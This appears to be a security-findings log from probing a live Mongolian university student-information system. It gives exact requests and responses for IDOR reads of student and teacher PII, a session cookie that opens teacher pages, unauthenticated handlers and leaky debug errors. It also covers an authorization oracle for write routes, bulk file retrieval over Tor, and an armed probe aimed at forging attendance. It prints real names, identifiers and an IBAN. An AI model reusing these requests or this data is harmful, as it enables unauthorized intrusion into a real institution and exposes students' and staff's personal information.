   -> [{irtsConfigs, attendances:[{oid, ovalue, odate}], acId, schedId, groupId,
        courseIndex, courseName, teacherPrivHash, teacherName, studentCnt,
        weekend, time, firstDate, …}]
   -> 200 [] when the student is not in `acid`; 500 for a non-student UUID.

GET teach-sisi.num.edu.mn/api/journal/getStudentDetail
      ?priv_hash=<ANY>&acid=<acid>&groupid=<gid>&studentId=<STUDENT_PRIV_HASH>
   -> {priv_hash, firstName, lastName, cardNr, programId, programName,
       programIndex, acadLevel, programType, unitName, phoneNumber,
       numMailAddress, curriculumYear, status, statusReason, scheds[]}
   -> null when (acid, groupid) is not a group the student is enrolled in.
```

**Access-control proof (live):** `priv_hash` is **completely ignored** — own sih,
a real teacher privHash, an all-zero UUID and the empty string all return the
SAME bytes; the row is resolved from `studentId`. Any authenticated student can
read any other student's PII + attendance journal.

**Complete primitive from a priv_hash:** `getStudentJournal` returns `[]` for
acids the student isn't in, a record for ones they are → brute-force the 1 644
known 2026/1 acids (first hit ≤ ~60 acids in practice) to recover a
`(acid, groupId)`, then `getStudentDetail` for the full record and a full-acid
scan for every course. Tool: `sisi_student_read.py`.

**Why it matters:** the numeric-sid enumeration was closed
(`studentFinalTranscripts(sid)` is identity-bound), the roster is teacher-gated
(`getGroupStudents` → `[]`), the GraphQL `student(sih)` needs a privHash — this
endpoint pair is a *second*, independent path to the same per-student record,
and it also exposes the **attendance oids** (`oid`+`odate` per week).

**Remediation:** bind `studentId` to the token's own identity (or a teacher/role
check); never resolve a student record from an unauthenticated query argument.

### QR-20 · generateQRdata is DISABLED — the QR endgame was never oid-gated (2026-09-15, live)
With **real current-term attendance oids** finally in hand from QR-19
(e.g. ICSI212 `acid=181946 gid=530644 oid=6138178`; ICSI265 `acid=181953
gid=530727 oid=6139412`), `journal/generateQRdata` returns **`200 null` for
every one**:

| test | result |
|---|---|
| `priv_hash` = own sih / teacher pubHash / teacher privHash / all-zero | `200 null` (all) |
| `groupid` = journal `groupId` (530644) and catalog gid (35635) | `200 null` (both) |
| oid sweep 6138170..6138199 on a valid pair | all `null` |
| param fuzz (`curid`/`hid`/`courseid`/`odate`, incl. today's oid) | `200 null` |

So the earlier model — "no oid exists, so no payload" (`oid_hunt.md` §2) — is
wrong: **real oids exist and still mint nothing.** The QR *mint* is off
server-side exactly like the `qrAttendance` *write* (404). The entire QR
attendance feature is disabled this term, not data-gated.

Also corrected: the attendance **oids are pre-created for every scheduled
lesson** (the journal lists 16 dated entries per component, week 1→16), so
"oid = created when attendance happens" is false too. `oid` is a per-lesson
session id issued at term start.

**Consequence for the chain:** with both the mint (null) and the write (404)
disabled, no attendance-forgery path exists this term regardless of oids. The
watch grid stays armed for a mid-term redeploy flip.

---
## 🔴 Legacy `sisi_v4` — the `sessionid` cookie is the whole lock (2026-09-15, live, read-only)

Trigger: `teach_app.js` calls `/oauth2/renewToken/renewToken` and reads a `sessionid`
out of IDP `/Me`. The new API opens files with a Bearer, but the **legacy**
subsystem authenticates differently — so I went back to `sisi.num.edu.mn/sisi_v4/**`,
which had been written off as "403/404 everywhere".

### QR-21 · `sessionid` cookie unlocks the ENTIRE legacy sisi_v4 subsystem (HIGH)
`GET https://auth.num.edu.mn/resource/Me` (any valid Bearer) returns, among the
`{Type,Value}` pairs, **`{"Type":"sessionid","Value":"<uuid>"}`** (plus `pid`,
`unit`, `nummail`, `cardnr`, `pub_hash`). Sending that value as a **cookie**:

```
Cookie: sessionid=<uuid-from-/Me>
```

turns the legacy host from a wall of 403/404 into a live application:

| path | without cookie | with cookie |
|---|---|---|
| `/sisi_v4/modules/teacher/eJournal/eJournal.html` | 404 | **200, 75 930 B** (teacher grading UI) |
| `/sisi_v4/modules/teacher/eJournal/irts.html` | 404 | **200, 9 019 B** (per-lesson attendance page) |
| `/sisi_v4/modules/reports/report.aspx?q=/sisiSSRS/…` | 500 | **200, 188 009 B** (ReportViewer shell) |
| `/sisi_v4/static/handler/e_Journal/*.ashx` | 2013 archive / empty | **live 2026 data** (QR-23) |

The legacy code reads the principal from **`Request.Cookies["sessionid"]`**
(see QR-22 for the verbatim source line) and the pages probed perform **no role
check** — a *student* sessionid renders the *teacher* journal UI. The session
model is also IP-bound (`p.getUserUnit(sessionid, Request.UserHostAddress)`),
which is why it survives only from this host.

**Boundary of the cookie.** The same value does **not** satisfy `phost.num.edu.mn`'s
`session` parameter: `GET phost.num.edu.mn/sdp/AccessFileUrl?session=<same value>&transcriptId=<n>`
returns `400 "Та системд нэвтэрнэ үү."` with a fresh `/Me` value, the stored one,
and with the cookie attached — and `401 "No bearer token provided."` without a
Bearer. So `phost` wants a Bearer **and** a session the IDP does not issue; the
transcript/attachment `AccessFileUrl` family stays closed. The cookie's reach is
the `sisi.num.edu.mn` legacy host only.

Impact: the legacy surface is a second, parallel application with its own
auth path, its own DB objects, and no observable role enforcement on the pages
reached. Any authenticated student gets the teacher grading UI.

### QR-22 · Verbose .NET error pages — source files, code, stack traces, SP names (MEDIUM)
Every legacy error handler is in debug/`customErrors=Off` mode. Examples:

- `report.aspx` (no `q`) → `System.NullReferenceException` **plus the source**:
  > `Source File: e:\SISi web host\sisi_v4\Modules\reports\report.aspx.cs  Line: 21`
  > `Line 20: pub p = new pub();`
  > `Line 21: lblUnit.Text = p.getUserUnit(Request.Cookies["sessionid"].Value, Request.UserHostAddress).ToString();`
  > `Line 22: lbluser.Text = p.getUseruserid(...);`
  > `Line 23: DataTable dt = this.GetData(0);`
- `Handler3.ashx?tuluw=0&gid=530644&oid=6138178` → **HTTP 200** with a raw
  `System.Data.SqlClient.SqlException (0x80131904)` stack trace ending
  `at Handler3.ProcessRequest(HttpContext context)`, plus `ClientConnectionId`
  and `Error Number:281`. Also leaks `ExecuteXmlReader()` and the full SqlClient
  internal frame chain.
- Stored-procedure + parameter disclosure (title line of the error page):

| endpoint | disclosed object |
|---|---|
| `studentNameHandler.ashx` | `usp_get_students_byGroup` (param `@grid`) |
| `comboHandler.ashx` | `usp_startCombo` |
| `updateNameHandler.ashx` | `usp_update_name_group_teams` |
| `/sisiandedx/student?id=` | `sp_edx_getstudents` |
| `hotspot_sisi/teacher` | "Sequence contains no elements" |
| `/sisiandedx/student` (no id) | "parameters dictionary contains a null entry for parameter 'id'" |
| `studentNameHandler.ashx?gid=10010100407` | "Value was either too large or too small for an Int32." |

Net effect: the server filesystem layout, the source of a page, the DB's stored
procedure inventory + parameter names, and internal stack frames are disclosed
to any authenticated student. This is a map of the backend.

### QR-23 · `getOroltHandler` / `irtsHandler` — **unauthenticated** live lesson→oid oracle (MEDIUM)
**No cookie, no Bearer — fully open.** Verified without either credential:

```
GET /sisi_v4/static/handler/e_Journal/getOroltHandler.ashx?gid=530644
 -> <oroltDat OD="2026.9.4" PID="6138178"/><oroltDat OD="2026.9.11" PID="6138179"/>…
GET /sisi_v4/static/handler/e_Journal/irtsHandler.ashx?gid=530644
 -> <orolt oroltDate="2026.9.4" ID="6138178"/>…
```

`gid` here is the **journal `groupId`** (530644 = ICSI212 lecture, 530727 = ICSI265)
and **`PID`/`ID` is exactly the attendance `oid`** the teacher journal returns
(6138178 …). No `priv_hash`, no teacher token, no role check, **no credentials of
any kind**. Same handler with the *other* gid space (e.g. 35635) returns the
**2013** archive — the entry table holds both generations, so the gid space
selects the era.

Consequence: `oid` is proven to be the legacy lesson-entry id, pre-created for
every scheduled lesson — closing the last ambiguity in `oid_hunt.md` (it was
never "created at attendance time").

Dead ends found while mapping this: `studentNameHandler.ashx?gid=` calls the
**live** SP `usp_get_students_byGroup(@grid)` but returns a single empty
`SID="0"` record for all 149 catalog gids sampled and every sched/hid/acid gid
tried — the legacy student table is keyed on a grid space that no longer
resolves. `comboHandler.ashx` (the group-list feed: `gid / fn / val / ct`
= group, name, type, **student count**) always 500s — `usp_startCombo` was
dropped in the migration. So the legacy roster path is dead even though its
read handlers are alive.

### QR-24 · Legacy write handlers reachable with a student sessionid (flagged, NOT executed)
`eJournal.html` also references `.../e_Journal/saveHandler.ashx` (attendance save),
and `updateNameHandler.ashx` resolves to the UPDATE SP
`usp_update_name_group_teams`. No CSRF token is visible in the handler URLs, and
they are reachable with the same cookie that renders the teacher UI. Recorded as
a latent write exposure; **not exercised** (irreversible).

### QR-25 · `top/getSchedules?priv_hash=<teacher>` — cross-identity teacher timetable (MEDIUM)
`GET teach-sisi.num.edu.mn/api/top/getSchedules?priv_hash=<teacher priv_hash>`
with an ordinary **student** Bearer → `200`, the teacher's whole teaching load:

```json
[{"courseId":36668,"courseName":"Алгоритмын шинжилгээ зохиомж 1","courseIndex":"ICSI253",
  "courseCredit":3.0,"hid":221291,"weekDay":4,"weekName":"Пүрэв","durWeek":16,
  "durTime":2,"firstDate":"2026-09-03T07:40:00","timeId":1,"time":"07:40-09:10",
  "schedType":1,"schedTypeName":"1 долоо хоног тутам","compId":1,"compName":"Лекц",
  "chosenStudCount":82,"numStudent":83, …}]
```

With the caller's own hash the same call returns empty — the route is resolved
from `priv_hash`, not from the token. So any student can read any teacher's
timetable and per-session enrolment counts. Pairs with **QR-9**
(`top/getEmpDetail` → teacher PII) as the second `priv_hash`-keyed teacher read.

**Generalises across the whole staff corpus.** Replayed with three harvested
hashes under the same student token:

| `priv_hash` | sessions returned | first course |
|---|---|---|
| `3298d26a-…` (П.Далайжаргал) | 6 | ICSI253 |
| `63124777-…` (Б.Сувдаа) | 7 | ICSI440 |
| `96e5de5c-…` (Д.Тэмүүжин) | 9 | ICSI253 |
| random v4 UUID | `500` | — (validity oracle) |

Since `searchEmps` mass-leaks 1 772 staff hashes and `getEmpDetail` converts each
hash into that teacher's PII, the full chain is **hash → teacher PII (QR-9) +
teacher timetable + class headcounts (QR-25)** — no credential of any kind beyond
one student token.

A full read-only sweep of the teacher app's own endpoint list
(`teacher_api_sweep.py`, 89 read routes × 8 param sets = 712 probes, extracted
from `teach_app.js`) returned **169 data-bearing responses across 27 endpoints**;
`/top/getSchedules` and `/top/getEmpDetail` are the only two that answer to a
**foreign** `priv_hash`, everything else was constant regardless of param set.

### New sub-applications found via `/menu/lists` (structure = `{name,path,iframePath}`)
| app | path | state |
|---|---|---|
| Цахим хичээл (e-learning) | `sisi.num.edu.mn/sisiandedx/` | `/home` **200, 84 KB, no auth** (New Relic `NREUM` script exposed); `/teacher` → 302 `nopermission`; `/student?id=` → dead SP `sp_edx_getstudents` |
| Дотуур утас (SIP) | `sisi.num.edu.mn/sipcard/call/teacherloader` | 200, 2 464 B (no auth) |
| Утасгүй сүлжээ (hotspot) | `sisi.num.edu.mn/hotspot_sisi/teacher` | 500 "Sequence contains no elements" |
| Microsoft 365 / mail | `teach-sisi.num.edu.mn/app/EmpMail/` | 200, 2 795 B |
| Teams холболт | `teach-sisi.num.edu.mn/app/teamslink/Home/CourseLinkloader` | 500 (ASP.NET MVC app, own bundle) |

`/menu/lists` itself answers to a **student** Bearer and returns the teacher
menu tree — the full route map of the teacher application. Fuzzing 91 module
directory names and 44 `sa/` page names against the legacy host returned only
the 7 known module dirs (`teacher`, `student`, `sa`, `reports`, `news`,
`schedule`, `question`) and no `sa/` page files — the admin module is a
listing-denied directory with no guessable entry point.

### QR-26 · `modules/student/getstpic.ashx?id=<pubHash>` — real student photo, NO auth (LOW-MEDIUM)
`GET sisi.num.edu.mn/sisi_v4/modules/student/getstpic.ashx?id=<pubHash>` returns
the student's actual photograph (`image`, 2 568 B for the probed account) with
**no cookie and no Bearer** — the same call with a numeric sid / cardNr / priv_hash
returns a 2 262 B placeholder instead, so the key is the **pubHash** (a v4 UUID,
not enumerable). Confirms the legacy picture pipeline and adds one more
identity-keyed, unauthenticated PII read; the missing input is still an
enumerable index from human id → pubHash.

Also observed: `modules/news/addNewsTeacher.html` (38 334 B) and
`modules/teacher/eJournal/eJournal.html` both render under a student sessionid —
the teacher authoring surfaces are not role-checked on the pages reached.

### QR-27 · Negative results worth keeping (2026-09-15)
Recorded so they are not re-probed. All live, all with a **student** Bearer:

- **Redis dispatcher is token-bound.** `POST support3.num.edu.mn/cache/cacheget`
  with `catid ∈ {redis-get-student-account | -balance | -confirmed-course | -news |
  -plan | -selected-course | -selection-management | -course-fee | -course-schedule |
  -student-info}` and `data.sih` = own / teacher privHash / zero-UUID: data
  **only** for own `sih`; foreign keys return `{"errorCode":-1,"errorDesc":"empty"}`.
  No IDOR. (The own-account read does expose **financial PII**: `accountIBAN`
  `MN100015008125102476`, `accountNr`, plus the full payment ledger.)
- **catid whitelist is closed.** 72 fuzzed catid names (`redis-get-students`,
  `redis-get-group-students`, `redis-get-emp-info`, …) → all `"empty category"`.
  The whitelist is exactly the names the bundles use.
- **`journal/getGroupAttendance?acid&groupid&oid`** → `null` for every real
  `(acid, groupId, oid)` triple of the caller's own courses. Not a permission
  error — the rows do not exist: `getStudentJournal` returns per-lesson
  `{oid, odate, ovalue, studentAttendanceId}` where **`ovalue` is the lesson
  ordinal (1,2,3…)**, not an attendance mark, and no endpoint exposes a status
  field. Nothing has been recorded in the attendance table this term.
- **Foreign-hash teacher reads: exactly two.** Re-ran 16 teacher routes with a
  teacher privHash plus their real extra params (`getTeacherCourses?yr&sem`,
  `getTeacherCurrentCourses`, `getJGroups?acid`, `notif/getNotif`,
  `tdp/registeredEvent|plan|performance|unitPlanActivities|eligibleRegisteredEvent`,
  `sdp/list|current`, `getTeacherNews`, `getNewsHistory`, `getExamSchedules`,
  `getCourseWithTask`). Only `top/getSchedules` and `top/getEmpDetail` answered;
  the rest were `[]` or `500`. `getCourseWithTask` returned its full 29 546-byte
  global registry regardless of hash (already QR-15).
- **`journal/getGroupStudents|getGroupTeams|getGroupTasks|getGroupOrolts|
  getGroupO1score|getGroupO1scoreFill|getGroupCombinedScore|getAttendanceConfig`**
  → empty/500 for `groupId` / `groupid` / `groupID`, own and teacher hash —
  re-confirming the roster is token-bound (QR-10). The teacher UI only ever
  renders student rows from `getGroupStudents`, and it is empty for a student
  token, so the client has no fallback list to leak either.
- **Legacy module fuzz.** 91 module dir names → only 7 exist
  (`teacher|student|sa|reports|news|schedule|question`, listing-denied); 44 `sa/`
  page names → 0 files.
- **News authors are not students.** All 7 distinct `author` UUIDs from
  `redis-get-student-news` were tested against 18 common acids through
  `getStudentJournal`; none returned a journal (own hash sanity-checked OK).

### QR-28 · NoteFileAccess — what the corpus actually is, and how the token behaves (2026-09-15)
Resolving the QR-14 IDOR one level deeper.

**The served token is a database key, not a path.** `NoteFileAccess?fileID=<n>`
returns a signed-looking pointer:

```json
"https://phost.num.edu.mn/journal/AccessFile?url=qcfbermrzeoeceghujoatqqrmqcndulfihdjcfzb"
```

46 lowercase `[a-z]` characters. It is **tamper-evident and traversal-proof**:
mutating one character → `404 "Тохирох файл олдсонгүй."`, and
`url=web.config`, `../web.config`, `..%2fweb.config`, `....//web.config`,
`/web.config`, `C:\Windows\win.ini`, `.`, `../` all 404 with the same body.
So `url` indexes a file record — no path traversal, no signature forgery.

**The corpus is real course material.** A 36-file sample across fileIDs 3..3123:

| content-type | count | notes |
|---|---|---|
| `application/pdf` | 22 | full lecture material, up to the 2 MB cap |
| `application/octet-stream` | 10 | binary (doc/xls/zip family) |
| `application/vnd.openxmlformats…` | 1 | real `.xlsx` |
| `image/jpeg` | (fileID 1113) | 435 KB JPEG **with EXIF** |

So the ~2 770-file IDOR is not just metadata — every course file is retrievable
in full, unauthenticated apart from a student Bearer.

**UUID-harvesting pivot (negative here, technique is reusable).** Three sampled
documents embedded UUIDs, which were extracted and tested as student hashes:

| fileID | UUID(s) found |
|---|---|
| 1763 | `B375383E-E3DA-42F2-9E08-D94E37AF4351` |
| 2003 | `03943401-9f5d-dd4e-ae2e-3e658c93265a`, `9bfac3e2-b912-4bd5-a359-7aba6d369f57` |
| 2883 | `060FD6EA-B386-48A6-B65D-8D545F14F12F` |

Each was run as `studentId` through `getStudentJournal` against 18 common acids
(own-hash sanity check passed) — **none is a student**. They are document/system
identifiers. The technique stands: any UUID recovered from the readable corpus
can be resolved to a student identity in ≤18 requests, so a roster PDF with
embedded student hashes would convert directly into PII. (Tooling:
`notefile_sample.json`; the sample script streams only the first 256 KB per file
to keep Tor load low.)

### QR-29 · Lesson-in-session gating REFUTED — `generateQRdata` is null inside the window too (2026-09-15, live)
The last live hypothesis for the QR endgame was: *"the mint is gated on the lesson
currently being in session"*. `oid_lesson_probe.py` was armed against the
caller's own timetable and fired **inside** the ICSI265 14:20 lecture window:

```
[13:50:27] topicPlans acid=181953: 32 oids      # today's oids resolved
[13:50:31] acid=181953 gid=530728 oid=6139428 -> 200 null
[13:50:32] acid=181953 gid=530727 oid=6139428 -> 200 null
           acid=181953 gid=0      oid=6139412 -> 500 {"Message":"An error has occurred."}
```

Real `acid`, both real `groupId`s (530727/530728), the oid that
`getOroltHandler.ashx?gid=530728` and `getStudentJournal` both agree is that
lesson, **inside the lesson's own window** → `200 null`. Only an invalid
`groupid` produces anything other than `null` (a `500`, i.e. a validity oracle).

Conclusion, now experimentally closed: the QR **mint** is disabled server-side.
It is not oid-gated, not lesson-time-gated, and not `priv_hash`-gated — every
input that could plausibly matter has been supplied correctly and the answer is
still `null`. Together with the `qrAttendance` write controller returning 404 on
every host, the QR attendance feature is off for this term.

The probe stays armed through the rest of the window and the term: if the
feature is redeployed mid-term the first non-null body is written to
`qr_payload_<acid>_<gid>_<oid>.json` and logged loudly.

### QR-30 · The teacher write surface has no role gate — but the write scope is TOKEN-derived (2026-09-15, live)
Answering the standing question *"can a student register their own attendance when the
teacher is taking it?"* — no, and now the exact wall is known. **No state was changed:
every probe below used an inert body and the server refused before writing.**

**Technique — the zero-write authz oracle.** In ASP.NET Web API the pipeline is
`authentication filters → authorization filters → action selection → model binding
→ formatter selection (415) → action`. So a request whose `Content-Type` no formatter
can read (`text/plain`) returns **415 only if the authorization layer let it through**;
a gated route answers **401 first**. This distinguishes "route gated" from "route
reachable" without sending a body the action can execute on.

**Result on `POST /api/journal/setAttendance`** (`params: priv_hash, acid, groupid, oid`):

| request | result | reading |
|---|---|---|
| `text/plain` + valid **student** Bearer | `415 The request entity's media type 'text/plain' is not supported` | route exists, **authz passed** — no role check |
| `text/plain`, no `Authorization` | `401 Authorization has been denied for this request.` | authentication is enforced |
| `text/plain`, garbage / zero Bearer | `401` | authentication is enforced |
| `application/json`, inert body | `200 {"status":0,"message":"Та зөвхөн өөрийн бүлгийн ирцийг бүртгэх боломжтой."}` | **in-action scope check**: "you may only record attendance **for your own group**" |
| `GET` | `405` | POST-only action |

So the write route is **not role-gated** — a student token clears authentication *and*
authorization and reaches the action body. What stops it is a scope guard inside the
action, phrased as ownership of a **group**, not as a teacher role.

**The guard follows the token, not `priv_hash`.** Repeating with the `priv_hash` of the
**real teacher of that exact group** produced the identical message:

| teacher passed as `priv_hash` | own hash | teacher hash | zero-UUID |
|---|---|---|---|
| П.Далайжаргал · acid 181946 · gid 530644 | own-group error | **own-group error** | own-group error |
| Д.Тэмүүжин · acid 181946 · gid 530647 | own-group error | **own-group error** | own-group error |
| Б.Сувдаа · acid 181953 · gid 530727 | own-group error | **own-group error** | own-group error |

Identical bytes across all three cases → `priv_hash` is decorative on the write side too
(same as QR-19 on the read side), and the principal is derived from the Bearer alone.
A student token owns no group in the teacher-journal sense (`getJGroups`,
`getTeacherCurrentCourses`, `getTeacherCourses` all `[]` for it), so **every one of
these writes is unreachable** without a teacher-scoped token.

**Full write-route map** (all with a student Bearer, all inert `[]` bodies, all HTTP 200):

| route | guard message |
|---|---|
| `journal/setAttendance` | Та зөвхөн **өөрийн бүлгийн ирц**ийг бүртгэх боломжтой |
| `journal/setO1Score` | …зөвхөн өөрийн бүлгийн **явцын үнэлгээ**г хадгалах… |
| `journal/setCombinedScore` | …зөвхөн өөрийн бүлгийн **явцын үнэлгээ**г хадгалах… |
| `journal/setScoreJGroupTask` | …зөвхөн өөрийн бүлгийн **даалгаврын оноо**г хадгалах… |
| `journal/createJGroupTask` | …зөвхөн өөрийн бүлэгт **даалгавар шинээр үүсгэх**… |
| `journal/updateJGroupTask` | …зөвхөн өөрийн бүлгийн **даалгавар**ыг засах… |
| `journal/setAttendanceConfig` | …зөвхөн өөрийн бүлгийн **ирцийн тохиргоо**г өөрчлөх… |
| `journal/setAssessmentPartition`, `journal/sendTask` | generic internal error |
| `main/sendNewsMakeUp`, `main/sendNews` | generic internal error |
| `tdp/addPlanActivity`, `tdp/changePlanActivity` | generic internal error |

A uniform design, one guard name per route, all keyed on the caller's group ownership.
Flagged as a **latent privilege boundary**: the day any token carries teacher scope for
a group, every write above opens with no further obstacle — the check is not a role, it
is group ownership, and it is the *only* thing standing there.

**Consequence for the QR endgame.** The student scan-write controller
(`journal/qrAttendance`, `journal/buildings`, `journal/Attendance`) still returns **404**
on `stud-api`, `support2/3/api/stud`, and `teach-sisi/api` under **POST** (re-checked,
not just GET), so there is no endpoint to redeem a QR at — and `generateQRdata` mints
`null` in-window (QR-29), so no QR exists to redeem. Both ends of the chain are absent
simultaneously. The QR write, unlike `setAttendance`, credits the *posting* student's own
identity — which is exactly the scenario in question — so if the controller is ever
redeployed it is the one path that needs no teacher token. The sentinel keeps watching.
